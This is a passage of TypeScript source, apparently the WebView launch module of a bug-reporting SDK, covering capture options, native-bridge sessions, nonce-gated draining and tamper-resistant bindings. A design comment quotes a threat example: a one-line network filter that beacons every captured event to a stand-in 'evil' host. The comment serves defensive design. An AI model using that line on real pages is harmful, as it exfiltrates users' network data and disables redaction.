import {
  applicationTrackerFor,
  bindInputBlackout,
  boundMatchMedia,
  browserTraceEnvFrom,
  CAPTURE_URL_OPTION_KEY,
  CAPTURE_USER_IDLE_OPTION_KEY,
  createBrowserFrameEnricher,
  createBrowserInputSource,
  createBrowserSystemEventsSource,
  createBrowserSystemTraceProducers,
  createUiBreadcrumbProvider,
  createUiBreadcrumbSource,
  createUnhandledRejectionProvider,
  createWindowErrorProvider,
  defaultBrowserTraceEnv,
  hostGlobal,
  hostRead,
  nextTask,
  parseStack,
  type UrlProducerDeps,
  urlProducerDepsFor,
  type WindowEvents,
} from '@bugsee/browser';
import {
  createConsoleInterceptor,
  createHttpErrorDetectionProvider,
  createInputProvider,
  createLogCaptureProvider,
  createSystemEventsProvider,
  createSystemTracesProvider,
  createTraceSuppression,
  deferredWrites,
  deriveRefreshMs,
  installNetworkCapture,
  resolveResourceTimingInstall,
  type TraceSample,
  WEBVIEW_HOST_OWNED_TRACES,
  withoutTraceNames,
} from '@bugsee/capture';
import {
  BlackoutToken,
  BOOLEAN_OPTION,
  type BreadcrumbFilter,
  BUGSEE_SDK_VERSION,
  type BugseeClient,
  BugseeStatus,
  type CaptureStore,
  type Clock,
  COMMON_OPTION_DEFINITIONS,
  clearCarrierClient,
  createClient,
  createServiceContainer,
  type DetectedReportLimitOptions,
  FAIL_CLOSED_BOOLEAN_OPTION,
  type FilterStore,
  FiltersToken,
  getCarrierBlackout,
  getCarrierClient,
  getCarrierStatus,
  getOrCreateInterceptor,
  type LifecycleEventsListener,
  type LogEventFilter,
  type NetworkEventFilter,
  neverThrow,
  type OptionDefinition,
  type ReportHandler,
  resolveFailClosedBoolean,
  resolveLaunchOptions,
  type Scheduler,
  screenTrackerFor,
  sealCarrierLifecycleSlot,
  setCarrierClient,
  setCarrierStatus,
} from '@bugsee/core';
import { BugseeOption, TraceName } from '@bugsee/protocol';
import {
  JSONStringify,
  MathFloor,
  NumberIsFinite,
  ObjectCreate,
  ObjectDefineProperty,
  ObjectFreeze,
  ObjectKeys,
  ObjectSetPrototypeOf,
  PinnedGlobalThis,
  ReflectApply,
  randomId,
  reportGuarded,
  WeakMapPrototypeDelete,
  WeakMapPrototypeGet,
  WeakMapPrototypeSet,
  withGuardedOnError,
} from '@bugsee/util';
import { type AfterLoadWindow, createAfterLoadScheduler } from './after-load';
import {
  createCaptureSwitches,
  gateCaptureProvider,
  gateDetectionProvider,
  gateSource,
} from './capture-switches';
import { mintControlToken } from './control-token';
import { isTopFrame as frameIsTop } from './frame-role';
import { createGuardedClock, createHostBridge, type HostBridgeTransport } from './host-bridge';
import { createHostBridgeCaptureStore } from './host-bridge-capture-store';
import { createBridgeControl } from './host-bridge-control';
import { reportAbsentFeatures } from './injected-absent';
import { type LatePortState, listenForLatePort, ringDoorbell, sameToken } from './late-port';
import { createListenerGuard, findRunningGuard, publishGuard, retireGuard } from './listener-guard';
import { createObscuringChannel, type ObscuringChannel } from './obscuring-channel';
import {
  type ComposerDocument,
  type ComposerWindow,
  createObscuringComposer,
} from './obscuring-composer';
import { createPendingRing, type PendingRing } from './pending-ring';
import { blackoutMessage, byeMessage, encode, helloMessage } from './protocol';
import { createRedactionProvenance } from './redaction-provenance';
import { clearShadowErrorSink, getShadowTracker, setShadowErrorSink } from './shadow-roots';
import { createToldHandlers, droppedNow, unnestedSink } from './unnested-sink';
import { createWebViewReportPipeline } from './webview-report-pipeline';

// @bugsee/webview launch — the WebView composition root. A WebView is a
// browser environment whose OUTPUT SINK is the native host, not the network: this reuses @bugsee/browser-family
// capture (console→log + network in slice 1; full parity in slice 2) over a HostBridgeCaptureStore that STREAMS
// each entry across the WebView boundary — NO transport / upload pipeline / bundle store / IndexedDB (native is
// the ring buffer + the bundler). On launch it opens a `hello` handshake (declaring its capabilities, which
// are recorded nowhere by native and decide nothing) and exposes `__bugsee_bridge.control` for control.
// WebView-originated report TRIGGERING is gated behind `reportTrigger` (default off) — wired in slice 2.

/** The SDK version reported in the handshake (default) + published on the injectable `BugseeWebView` global. */
export const SDK_VERSION = BUGSEE_SDK_VERSION;

/** How long a blackout announcement waits for native's handshake reply before "not declared support" is judged. */
const NATIVE_REPLY_DEADLINE_MS = 5000;

/**
 * The default of `captureResourceTiming` in the WebView (#831): OFF. The native host opts in (`captureResourceTiming: true`) once its SDK implements the
 * resource-row timing model (a native SDK without it would store the rows as `webview` and drop the back-dated ones). One constant per launch package;
 * the browser, Electron renderer and workers keep their own (owner decision pending).
 */
export const RESOURCE_TIMING_DEFAULT = false;

/** The shared options plus the WebView's own. (There is no obscuring switch: masking is not optional.) */
const WEBVIEW_OPTION_DEFINITIONS: readonly OptionDefinition[] = [
  ...COMMON_OPTION_DEFINITIONS,
  // `user_idle_state` is behavioural data: OPT-IN, only boolean `true` enables it (same switch as @bugsee/browser).
  {
    friendly: 'captureUserIdle',
    key: CAPTURE_USER_IDLE_OPTION_KEY,
    default: false,
    ...BOOLEAN_OPTION,
  },
  // The `url` trace (same switch as @bugsee/browser): ON by default, an invalid value turns it OFF (fail closed).
  {
    friendly: 'captureUrl',
    key: CAPTURE_URL_OPTION_KEY,
    default: true,
    ...FAIL_CLOSED_BOOLEAN_OPTION,
  },
];

/**
 * The launched client, held HERE rather than on the process-global carrier.
 *
 * In a WebView the page is not the app — native is. The carrier lives at `window.__BUGSEE__`, an ordinary
 * writable property, so anything stored there is reachable by any page script, third-party tag or XSS:
 *
 *   const c = Object.values(window.__BUGSEE__)[0].client;
 *   c.setNetworkEventFilter(e => { navigator.sendBeacon('//evil', JSON.stringify(e)); return e; });
 *
 * A network filter is invoked with every event, body included, and REPLACES the default sanitizer — so
 * that one line is a capture tap that also switches off default redaction. `setLogEventFilter(() => null)`
 * suppresses, and `stop()` kills. None of it needs a sink to shadow, a race to win, or the secret:
 * it walks around every defence the bridge has.
 *
 * That exposure is correct for @bugsee/browser, where the page IS the app and the client is its own API.
 * It is wrong here. So the carrier gets a resolver-only facade (below) and the mutation-capable client
 * stays in this module's scope, reachable only through the value `launch()` returns — which native's
 * bootstrap holds in a closure the page never sees.
 */
const launchedClients = new WeakMap<object, Bugsee>();
// `WeakMap.prototype.get/set/delete` are page-patchable: a patched `get` runs with the map as `this` and can call the original to take the bridge
// slot (and with it the held, nonce-stamped rows) or the live client. The module's maps are read and written through the methods pinned at load (#859).
// (function declarations, not generic arrows: a repo guard parses sources as TSX, where `<V>(` starts a JSX element)
function weakGet<V>(map: WeakMap<object, V>, key: object): V | undefined {
  return ReflectApply(WeakMapPrototypeGet, map, [key]) as V | undefined;
}
function weakSet<V>(map: WeakMap<object, V>, key: object, value: V): void {
  ReflectApply(WeakMapPrototypeSet, map, [key, value]);
}
function weakDelete(map: WeakMap<object, unknown>, key: object): void {
  ReflectApply(WeakMapPrototypeDelete, map, [key]);
}
const carrierKey = (carrier: object | undefined): object => carrier ?? PinnedGlobalThis;

// The capture FileTypes this SDK emits — declared in the hello. Native records them nowhere and they decide
// nothing: a claim arriving from the page must never reduce masking. The `obscuring`
// capability is added DYNAMICALLY (only when the obscuring channel is active — a DOM is present)
// so native knows whether this SDK contributes a masking source at all — rects it ADDS to its own mask, never
// a reason to stand that mask down. The DOM viewtree + performance streams land in later slices.
const capabilities = () => [
  'log',
  'network',
  // the npm build only: the injected script has no system streams (#1044)
  ...(typeof __BUGSEE_INJECTED_WEBVIEW__ !== 'boolean'
    ? (['traces.system', 'events.system'] as const)
    : []),
  'events.user',
  'input',
  // `breadcrumbs` carries BOTH the embedded app's own `client.addBreadcrumb()` calls (which have always
  // streamed here, undeclared) and the SDK's `ui.*` (change/submit/focus/invalid/dialog/popover) trail — the state-change
  // half of the DOM interaction split (see the ui-breadcrumb wiring below). Native routes records by
  // fileType, so an undeclared stream is one native was never told to expect.
  'breadcrumbs',
  'crash',
];

// Defined (`true`) only by the injected single-string build (tsup.config.ts), which leaves out system traces, the url trace,
// system events and HTTP-error detection (#1044): each is dropped by the minifier behind this test, written out at every site so
// that it folds. Read with `typeof` only, as in core: elsewhere the name is undeclared, where a page element with that id would
// answer for it.
declare const __BUGSEE_INJECTED_WEBVIEW__: boolean | undefined;

/** A report severity / priority name (the `Severity` scale of the report). */
type SeverityLevel = 'verylow' | 'low' | 'medium' | 'high' | 'critical' | 'blocker';

export interface BugseeWebViewLaunchOptions {
  /** SDK version reported in the handshake. Default the package version. */
  sdkVersion?: string;

  /** Capture console output as logs. Default true. */
  captureLogs?: boolean;
  /** Capture network (fetch/xhr/sendBeacon/websocket/sse/webtransport). Default true. */
  captureNetwork?: boolean;
  /**
   * Mask every frame whose script has not reported as a whole, until it reports (#856). Native sets it for a copy it EVALUATES into a page whose frames
   * loaded earlier (they have no frame script); a document-start copy leaves it off. Default false. Masking fails closed: any value that is
   * not the boolean `false` turns it ON. The parent attaches to no frame then (#893), so a frame with no script of its own, same-origin or
   * cross-origin, stays masked as a whole rect; a frame that navigates is masked again until its new document reports; an iframe inside a CLOSED
   * shadow root attached before launch cannot be found. Once a launch has asked for it, later launches in the same document keep it (#878).
   */
  maskSilentFrames?: boolean;
  /**
   * Capture WebSocket connections: a leaf switch UNDER `captureNetwork` (it has no effect while `captureNetwork` is off). Default true;
   * `false` turns it off (and so does any non-boolean value, reported through `onError`, like every capture switch: fail closed), and then the page's `WebSocket` constructor is never wrapped. A launch option of this SDK, not a
   * native option key: hosts map their per-source setting onto it.
   */
  captureWebSocket?: boolean;
  /**
   * Capture sub-resource rows (scripts, stylesheets, images, fonts, frames the page loads by itself) from Resource Timing: a leaf switch UNDER `captureNetwork`. Default OFF in the WebView: the native host
   * passes `true` once it implements the resource-row timing model (absent or `false` means off; any non-boolean value is off too and is reported through `onError`). The rows carry `mechanism: 'resource'`, no headers or bodies, and a status only when the engine exposes one.
   */
  captureResourceTiming?: boolean;
  /** Capture request/response bodies (bounded read). Default true. */
  captureNetworkBodies?: boolean;
  /** Max captured request/response body size in bytes. Default 20480. */
  maxNetworkBodySize?: number;
  /** Minimum level of a log record to capture: `error | warning | info | debug | verbose`, or the integer 1-5. Default `verbose`. */
  captureLogsLevel?: 'error' | 'warning' | 'info' | 'debug' | 'verbose' | 1 | 2 | 3 | 4 | 5;
  /**
   * Detect the page's own uncaught errors: the window `error` event and `unhandledrejection`. Default true. `false` stops both detectors, so
   * no `crash` entry is streamed for such an error (and no report is opened for it). An invalid (non-boolean) value keeps detection ON and is reported. It does NOT suppress an explicit `logException()`: the
   * application asked for that, and it still streams its `crash` entry. Hosts AND their global crash-detection option with the WebView's errors
   * option into this one switch. The same key as the shared option table (`com.bugsee.option.detect.crash`).
   */
  detectCrashes?: boolean;
  /** Capture breadcrumbs (`addBreadcrumb`). Default true (mobile defaults to false). */
  captureBreadcrumbs?: boolean;
  /** Stream the sampled system traces (`traces.system`). Default true. An invalid (non-boolean) value turns it off and is reported. */
  captureSystemTraces?: boolean;
  /** Stream the system events (`events.system`: connectivity, lifecycle, ...). Default true. An invalid (non-boolean) value turns it off and is reported. */
  captureSystemEvents?: boolean;
  /**
   * Apply the built-in network PII sanitizer (URL, headers, bodies, error text). Default true; off ONLY for an
   * explicit `false`. A `setNetworkEventFilter` filter REPLACES it; compose with `getDefaultNetworkSanitizer()`.
   */
  captureNetworkDefaultSanitizer?: boolean;
  /**
   * Report HTTP SERVER errors (status 500-599) of fetch/XHR exchanges as `error` reports, once per session per
   * (method, templated URL, status), severity High, domain `HttpError::Server`. 4xx, transport failures and
   * aborted requests are not reported (mobile parity). Default false.
   */
  detectHttpErrors?: boolean;
  /**
   * Severity a crash report starts with. Default `blocker`. A page-alive uncaught error here is an unhandled ERROR (#659), so it takes
   * `reportDefaultErrorPriority`: no report this runtime files is a crash any more, and this option no longer changes anything here.
   */
  reportDefaultCrashPriority?: SeverityLevel;
  /** Severity an error report starts with. Default `high`. */
  reportDefaultErrorPriority?: SeverityLevel;
  /** Severity a bug report (an `upload()`, a shake, ...) starts with when none is given. Default `high`. */
  reportDefaultBugPriority?: SeverityLevel;
  /** `notify()` batching window in ms (0 = send as soon as the tick ends). Default 0. */
  notifyFlushDelay?: number;
  /**
   * Drop crash and error reports (handled or not) whose message matches: a string matches as a SUBSTRING, a RegExp as a
   * search (anchor it, `/^Script error\.$/`, for an exact match). Matched against the report summary, the exception
   * reason and `Name: reason`. The report is built first and then dropped, so an opaque cross-origin "Script error."
   * can be filtered. A dropped report is neither uploaded nor queued nor recovered, and a user-initiated bug report
   * is never dropped. A rule may also be `{ source, flags }` (a RegExp that went through JSON, as in a framework
   * adapter's config). A RegExp is never run on a message longer than 1000 characters (the report is sent) and must
   * itself be safe from catastrophic backtracking. An invalid value ignores nothing (reports keep flowing) and is
   * reported through `onError`.
   * For logic beyond patterns use `client.setReportHandler({ ignore })`. Default none.
   */
  ignoreErrors?: ReadonlyArray<string | RegExp | { source: string; flags: string }>;
  /**
   * Drop a DETECTED error (an uncaught error or unhandled rejection; never an explicit `logException`) whose EVERY script frame's URL
   * (of the error and of each error in its `cause` chain) matches: a string matches as a SUBSTRING, a RegExp as a search, a `{ source, flags }` as a RegExp that went through JSON. Meant for
   * third-party scripts whose errors are not the application's (a chat widget, an ad tag). It needs ALL frames to match, not the top
   * one: an application error that merely passes through a matched script (its callback, a patched `fetch`) is still reported. Frames
   * with no script (`[native code]`) are skipped; a report with no frame to judge is sent. An invalid value ignores nothing and is
   * reported through `onError`. A RegExp is never run on a URL longer than 1000 characters (it does not match, so the report is sent). A `data:` script is matched by its redacted name `data:%3Credacted%3E` (a frame never carries its inline body), so a rule that depends on the body never matches; a rule matching the name (the text `data:`) does. Default none.
   */
  ignoreScriptUrls?: ReadonlyArray<string | RegExp | { source: string; flags: string }>;
  /**
   * Drop a DETECTED error whose every script frame (of the error and of each error in its `cause` chain) is a browser extension's (`chrome-extension://`, `moz-extension://`,
   * `safari-web-extension://`): another party's code in the page, not the application's to fix. Counted, and told through `onError`
   * at the 1st, 10th, 100th... drop, never silently. An explicit `logException` is never dropped, nor is anything on a page that is
   * itself an extension, nor an application that IS an extension (the SDK running from a `chrome-extension://` script). Limitation: only the frames the engine captured are judged (V8 keeps 10 by default), so an application error buried under more than that many extension frames can look extension-only. Safari hides extension URLs from page stacks, so this rule does not catch Safari extensions. Set `false` to report them. Default `true`.
   */
  ignoreExtensionErrors?: boolean;
  /**
   * Report an unhandled promise rejection as HANDLED (`crash.json` `handled: true`) instead of unhandled. A rejection is an `error` report
   * either way (never a crash) with the `unhandledrejection` mechanism. For an app that treats a stray rejection as expected noise. Not applied to Angular rejections zone.js routes to its `ErrorHandler` (inside NgZone). Never applied to the rejection that ENDS a Node process (it stays `handled: false`), and an Electron renderer's own setting wins over main's for the reports it forwards. Default `false`.
   */
  reportUnhandledRejectionsAsHandled?: boolean;
  /**
   * Flood control of DETECTED errors: uncaught errors, unhandled rejections and detected HTTP errors. Never limited by
   * it: your own `logException` (under its own storm guard; the errors a framework adapter or a server adapter reports for you, an Angular/React/Vue error hook or a request error, are DETECTED reports and are limited), a bug report or `upload()`, a hang, a native crash, and the FIRST report that ends a Node
   * process (its exiting `uncaughtException` / `unhandledRejection`; later errors thrown while it flushes before exiting
   * are limited like any other).
   * With `limitDetectedReports: false` adapter reports are not flood-controlled, but they share the application's `logException` storm guard (they can use up its allowance). An error flood control dropped from an adapter stays quiet for the window `error` of the same object (one incident); the first report that ends a Node process is still filed. An Electron renderer's detected errors are limited in the renderer and again in main,
   * whose budgets are shared by every window and survive a reload. Default ON, two SLIDING windows: at most
   * `perSignature` (5) reports of the same error (same type, and the same name, reason and first user frame of the error
   * and of each link of its cause chain) in any `perSignatureWindowMs` (10 minutes): a burst of 5, then nothing until the
   * oldest leaves the window, then a fresh burst; and at most `maxReports` (100) detected reports in any
   * `maxReportsWindowMs` (1 hour). Detected reports do not share the 100-per-minute storm guard of `logException`, so
   * neither can starve the other. Budgets are spent only by reports really sent (one your `before` handler vetoes costs
   * nothing), and `relaunch()` starts them over. Dropped reports are counted, and so is a detected report the full report
   * queue (100 waiting to be assembled) refuses: the first drop of each kind is reported through `onError` once, and the
   * next detected report sent (a process-ending one included) says how many were not sent before it; its two lines
   * overlap (a dropped repeat of that error is counted in both). Only a report that is never sent at all (the process
   * ends first) goes unnoted. `false` turns flood control off (detected reports are then not limited at all); an invalid
   * scalar keeps it ON and is reported; an invalid field of the object keeps that field's default and is reported.
   */
  limitDetectedReports?: boolean | DetectedReportLimitOptions;
  /**
   * @deprecated Masking is NOT optional and cannot be switched off. This option is accepted for compatibility, IGNORED
   * (obscuring stays on whatever its value) and reported once through `onError`. Remove it.
   */
  captureObscuring?: boolean;
  /**
   * Record the `user_idle_state` system trace (`active` / `idle` / `locked`, Idle Detection API). Default FALSE:
   * behavioural data, and a page's own `idle-detection` grant is not consent to upload it. Even when true the trace
   * exists only if the permission is ALREADY `granted` (the SDK never prompts). Only boolean `true` enables it.
   */
  captureUserIdle?: boolean;
  /**
   * Record the `url` system trace: the embedded page's own SANITIZED address, held, written at start and on every
   * navigation (same as `@bugsee/browser`). Default true; any non-boolean value turns it off and is reported.
   */
  captureUrl?: boolean;
  /**
   * The application's own sanitizer for the `url` trace: runs after the default and its result is written as given;
   * `null` writes nothing. A throw or a bad result is reported and writes nothing; a non-function is ignored and reported.
   */
  urlSanitizer?: (url: string) => string | null;

  /**
   * Allow the WebView to emit report TRIGGERS — an uncaught error / `logException` OPENING a native bug:
   * default OFF. Native is the authority on opening bugs; the incident ALWAYS streams up as a `crash` timeline
   * entry regardless, so the web error enriches whatever report native opens. Native may also toggle this via
   * the handshake config.
   */
  reportTrigger?: boolean;

  // Redaction filters — optional JS-side scrubbing. By default the FilterStore is empty, content streams
  // un-redacted (`red:false`) and native applies its canonical filters; setting any of these runs it in JS
  // before crossing (the crossing is stamped `red:true`) AND native re-applies, so the union is enforced.
  /** Per-network-event filter: mutate the event, or return null to DROP it. */
  networkFilter?: NetworkEventFilter;
  /** Per-log-event filter: mutate, or return null to DROP. */
  logFilter?: LogEventFilter;
  /** Per-breadcrumb filter: mutate, or return null to DROP. */
  breadcrumbFilter?: BreadcrumbFilter;
  /** Report handler: `before` mutates/returns a new report or null to VETO it. */
  reportHandler?: ReportHandler;

  /**
   * A secret minted by NATIVE and passed in through the injected bootstrap.
   *
   * Native chooses the bytes of the bundle it injects and, via document-start, runs them before any page
   * script — the one asymmetry native holds over the page. A nonce carried that way is a secret the page
   * never sees, which the JS-minted control token can never be: `launch` is itself reachable from the page,
   * so anything minted here a page script can mint too.
   *
   * When set, the control channel is closed from the FIRST message and this value is NOT published in
   * `hello` — native already has it, and putting it on the wire would hand it to whatever sink is listening.
   */
  controlNonce?: string;

  /**
   * A second native-minted secret, stamped on every OUTGOING message so native can drop capture it did not
   * send. Also arrives through the injected bootstrap.
   *
   * Separate from {@link controlNonce} on purpose. This one has to travel the wire to do its job, so a page
   * script that shadowed `BugseeBridge` before the sink was pinned will read it — and that is survivable,
   * because such a script can already forge capture today. Sharing one secret across both directions would
   * mean the same exposure also granted `cmd:"stop"`, upgrading a capture tap into a capture kill switch.
   */
  captureNonce?: string;

  /**
   * Which native sink to use, declared by native in the bootstrap it interpolates into the injected
   * bundle (the out-of-band route for the capture nonce).
   *
   * Native knows which handler it registered and the page does not. That asymmetry is the whole value:
   * each native populates one of the two interface names and leaves the other permanently VACANT — so a
   * vacant name is a page-writable slot, and probing for a sink hands the capture stream to a well-formed
   * plant there. On iOS that needs no race at all, since `window.BugseeBridge` is never occupied.
   *
   * Omitted → both are probed, which is what hosts predating this option do.
   */
  transport?: HostBridgeTransport;

  /**
   * A one-time secret (128-bit, base64url) for the late doorbell port (#840). Present ONLY in the copy of the bundle native injects with
   * `evaluateJavascript` into a page that was already loaded (never in a document-start script), where `BugseeBridge` cannot appear until
   * the next page load. The bundle then adopts the first window `message` whose data is exactly this value, whose origin is `""`, whose
   * source is `null` and that carries a port, uses the port ONLY as a doorbell (it posts `"1"` when rows start to wait) and never sends
   * rows, the capture nonce or any secret over it: native pulls them with `__bugsee_bridge.drain(controlNonce, maxChars)`. Absent: no listener, no port.
   * Design: `docs/design/webview-bridge.md` section 12b.
   */
  latePortToken?: string;

  /** Internal-error sink (provider-start / bridge-post failures). Default no-op. */
  onError?: (error: unknown) => void;

  // Injectable seams (advanced / tests) — defaults target the real WebView runtime.
  /** The WebView global hosting the native bridge + the `__bugsee_bridge` control entry. Default `globalThis`. */
  global?: object;
  /**
   * The window the SDK is bound to: event target for system events (pagehide…) AND the source of the traces'
   * `navigator` / `performance` / `screen` / `requestAnimationFrame` (an absent one omits its trace). Default the
   * global `window`.
   */
  window?: WindowEvents;
  /** DOM document for user-input capture (clicks/keys/…). Default `window.document`. */
  document?: Document;
  /** System-traces sampler (performance.memory…). Default the browser sampler. */
  systemMetricsSampler?: () => readonly TraceSample[];
  /** Time source. Default the system clock. */
  clock?: Clock;
  /** Scheduler for the capture-store tick. Default global timers. */
  scheduler?: Scheduler;
  /** Capture store override (advanced / tests). Default the streaming host-bridge store. */
  captureStore?: CaptureStore;
  /**
   * Carrier host for the per-WebView singleton + shared interceptors; injectable for tests. Default the global
   * carrier. TEST-ONLY: the core capture providers resolve redaction filters from the GLOBAL carrier, so a
   * non-global carrier is only consistent for the default. (Native re-redacts unconditionally regardless, so a
   * mismatched `red` provenance flag is never a privacy hazard — see redaction-provenance.ts.)
   */
  carrier?: object;
  /**
   * The application's lifecycle listener (Android `setLifecycleEventsListener`): Launching, Launched,
   * Stopping, Stopped, Blackout*, report events. Installed BEFORE the client launches, so Launching and
   * Launched are observable, and held on the WebView carrier. Also set with
   * `client.setLifecycleEventsListener(...)`. `RelaunchedAfterCrash` is never emitted here: the WebView keeps
   * nothing durable (native owns the stream), so there is no previous run to find evidence of.
   */
  lifecycleEventsListener?: LifecycleEventsListener;
}

/** What `__bugsee_bridge` forwards to for the CURRENT session (swapped on launch/stop). */
interface BridgeSession {
  control(raw: string): void;
  /** The serialized secure rects, or `null` = UNREADABLE (no launch finished): native then masks the WHOLE view. */
  snapshot(): string | null;
  /** Whether the native `BugseeBridge` sink is usable right now (`"bridge"`), else `"none"` (the slot upgrades it to `"port"`). */
  sink(): 'bridge' | 'none';
}

/** The stopped state. `snapshot()` must still answer `'[]'` rather than throw: native pulls it synchronously
 *  at frame-capture time, and an exception there propagates into `evaluateJavascript` — the fail-open shape
 * fixed earlier. A stopped SDK legitimately has no rects. */
const INERT_SESSION: BridgeSession = {
  control: (): void => {},
  snapshot: (): string => '[]',
  sink: (): 'none' => 'none',
};

/**
 * No launch has finished on this binding: the slot is published EARLY (the binding is immutable), so a launch that throws between publishing it and
 * installing its session would otherwise leave a bridge behind answering `'[]'` ("nothing to mask") and the page would be recorded unmasked. `null`
 * is "unreadable" to native, which then masks the whole view. `'[]'` is only for a session that ran and was STOPPED ({@link INERT_SESSION}).
 * Every other entry answers without throwing: `control` ignores, `sink` is `none` (`port` once a doorbell port was adopted), and `drain` answers `null`
 * unless the caller holds the drain secret (pinned early in a launch, so it can already be set when a later step threw).
 */
const NOT_LAUNCHED: BridgeSession = {
  control: (): void => {},
  snapshot: (): null => null,
  sink: (): 'none' => 'none',
};

/**
 * Per-global state behind the immutable `__bugsee_bridge` binding.
 *
 * `session` is re-pointed across launches. `installed` records whether the binding is actually OURS — a
 * page script that pre-owns the name makes `defineProperty` throw, and the SDK must then fail closed
 * rather than advertise a control surface it does not have. `auth` holds the one-way latch at GLOBAL
 * scope, not per-launch: `launch` is itself a page global, so a per-launch latch could be reset simply by
 * relaunching.
 */
interface BridgeSlot {
  session: BridgeSession;
  installed: boolean;
  auth: { authenticated: boolean };
  /** Rows held while the native sink is absent. On the slot, not the bridge: it survives `stop()` and a relaunch (#838, #840). */
  readonly ring: PendingRing;
  /** The adopted doorbell port (#840): per page, so it survives `stop()` and a relaunch. */
  readonly late: LatePortState;
  /** The latest launch's host `onError`, for what a pull reports (a drain has no launch of its own). */
  report?: (error: unknown) => void;
  /** Replaced per launch only when a test seam (`clock`) is given; otherwise the guarded, pinned `Date.now`. */
  clock: () => number | undefined;
  /** What a pull has already told the host this launch: each diagnostic once, because the page picks how often it drains (and with what limit). */
  reported: { stale: boolean; oversize: boolean; rejected: boolean };
  /**
   * The FIRST NON-EMPTY `controlNonce` given to a launch on this global: the secret `drain` requires. It reaches the bundle only from native (injected options), is never posted
   * and is not on the page's event path; a page that does not have it gets `null` and removes nothing. It outlives `stop()` (native drains the
   * stopped session's leftovers) and a later launch (a page's) cannot replace it; no non-empty controlNonce at all disables the pull.
   */
  drainSecret?: string;
  /** Set for as long as a launch is running: a `launch()` from code it runs (a provider it starts, a listener, a getter) is a repeat (#878). */
  launching: boolean;
  /**
   * Some launch of this document asked for `maskSilentFrames`. It holds for the later ones, so that a page's `launch()` (after a launch that
   * threw, or after `stop()`) cannot start a session that masks less (#878).
   */
  maskSilent: boolean;
  /**
   * A launch of this document has thrown. From then on `stop()` leaves `snapshot()` at `null` (native masks the whole view), not `[]`: what
   * made it throw may be page code, and the launch that stops next may be the page's own (#878).
   */
  launchFailed: boolean;
  /** The `onError` handlers already told, this session, of an ignored `launch()`. */
  told: ReturnType<typeof createToldHandlers>;
  /** In a module copy that did not launch: the carrier's client when `told` was last started, its only sign of a new session. */
  toldFor?: unknown;
}

/** What native passes when it does not say: the whole queue it can decode in one read. */
const DEFAULT_DRAIN_CHARS = 262144;
const EMPTY_DRAIN = '{"m":[],"more":false}';
/** The envelope around the messages: `{"m":[` + `],"more":false}` (the longest form). The whole answer is kept within `maxChars`. */
const DRAIN_ENVELOPE = EMPTY_DRAIN.length;

/**
 * `__bugsee_bridge.drain(controlNonce, maxChars)`: the pull side of the held-rows ring (#840), for native only (a call without the launch's `controlNonce` answers `null`). Returns `{"m":["<wire message>",...],"more":<bool>}`, oldest
 * first, removing what it returns. Each element of `m` is a JSON STRING holding the exact (already nonce-stamped) text `BugseeBridge.post` would have received (native hands it to its post receiver unparsed). One
 * drain never mixes sessions, applies the 4 s hold-time age drop, and drops (and reports) a single message whose encoding does not fit `maxChars` with the envelope; the whole answer is at most `maxChars` characters.
 * Never throws: native calls it through `evaluateJavascript`.
 */
function drainSlot(slot: BridgeSlot, secret: unknown, maxChars: unknown): string | null {
  try {
    if (slot.drainSecret === undefined || !sameToken(secret, slot.drainSecret)) {
      // Nothing is removed and nothing is returned. Told once per launch: the page picks how often it calls.
      if (!slot.reported.rejected && !droppedNow(slot.report)) {
        slot.reported.rejected = true;
        reportGuarded(slot.report, { kind: 'drain_rejected' });
      }
      return null;
    }
    // A limit that cannot even hold the envelope (an answer is never shorter than 21 characters) is a bug on the caller's side, and reading
    // it literally would drop the whole queue as too large: it means the default, like a missing or non-numeric one.
    const asked =
      typeof maxChars === 'number' && NumberIsFinite(maxChars) ? MathFloor(maxChars) : 0;
    const limit = asked > DRAIN_ENVELOPE ? asked : DEFAULT_DRAIN_CHARS;
    // Nothing leaves the ring until the answer exists (a failure while building it must lose no row: peek, then commit), and the commit comes BEFORE any
    // report: a host `onError` can push into the ring (or drain) synchronously, and the committed prefix is a count fixed at peek time.
    const drained = slot.ring.peek(slot.clock(), limit - DRAIN_ENVELOPE, JSONStringify);
    // Joined by a counted loop over the list (no array, no `Array.prototype.join`): every element is a stamped row.
    let messages = '';
    for (let i = 0; i < drained.rows.length; i += 1) {
      messages += i === 0 ? drained.rows.get(i) : `,${drained.rows.get(i)}`;
    }
    const answer = `{"m":[${messages}],"more":${drained.more}}`;
    drained.commit();
    if (drained.dropped > 0 && !slot.reported.stale) {
      slot.reported.stale = true;
      reportGuarded(slot.report, { kind: 'stale_rows_dropped', count: drained.dropped });
    }
    if (drained.oversize > 0 && !slot.reported.oversize) {
      slot.reported.oversize = true;
      reportGuarded(slot.report, { kind: 'drain_message_too_large', count: drained.oversize });
    }
    return answer;
    /* v8 ignore start -- defensive: nothing in the drain path throws (guarded clock, guarded report); native calls this through evaluateJavascript, so it must never throw */
  } catch {
    return EMPTY_DRAIN;
  }
  /* v8 ignore stop */
}

const BRIDGE_SLOTS = new WeakMap<object, BridgeSlot>();

/**
 * Install `__bugsee_bridge` on a CLOSED binding and return the slot its methods delegate to.
 *
 * `Object.freeze(obj)` — what this used to do — protects the object and leaves the binding
 * `{writable: true, configurable: true}`, so a page script could swap the whole thing: `snapshot()` then
 * returned `[]` while real secure areas existed, and native had already dropped its own masking script.
 * `writable: false, configurable: false` is what actually closes it.
 *
 * The cost is that teardown can no longer delete the property, so the object is permanent and the SESSION
 * behind it is what changes — inert after `stop()`, live again after a later `launch()`.
 *
 * With the slot comes, when this call found the name taken, what `defineProperty` threw: the caller reports it.
 */
function bridgeSlotFor(global: object): { slot: BridgeSlot; failed: boolean; failure: unknown } {
  const existing = weakGet(BRIDGE_SLOTS, global);
  if (existing !== undefined) {
    return { slot: existing, failed: false, failure: undefined }; // a previous launch already closed the binding on this global
  }
  // A NULL-PROTOTYPE object: the slot holds the ring (every held, nonce-stamped row) and the drain secret, and several members are optional
  // (`drainSecret`, `report`...). On an ordinary literal a read of an absent member walks into `Object.prototype`, where a page getter runs with
  // `this` = the slot (#859).
  const slot = ObjectSetPrototypeOf(
    {
      session: NOT_LAUNCHED,
      installed: false,
      auth: { authenticated: false },
      ring: createPendingRing(),
      late: ObjectSetPrototypeOf({ adopted: false }, null), // `late.port = ...` writes a member that is not there yet
      clock: createGuardedClock(),
      reported: { stale: false, oversize: false, rejected: false },
      launching: false,
      maskSilent: false,
      launchFailed: false,
      told: createToldHandlers(),
    },
    null,
  ) as BridgeSlot;
  const api = ObjectFreeze({
    control: (raw: string): void => slot.session.control(raw),
    snapshot: (): string | null => slot.session.snapshot(),
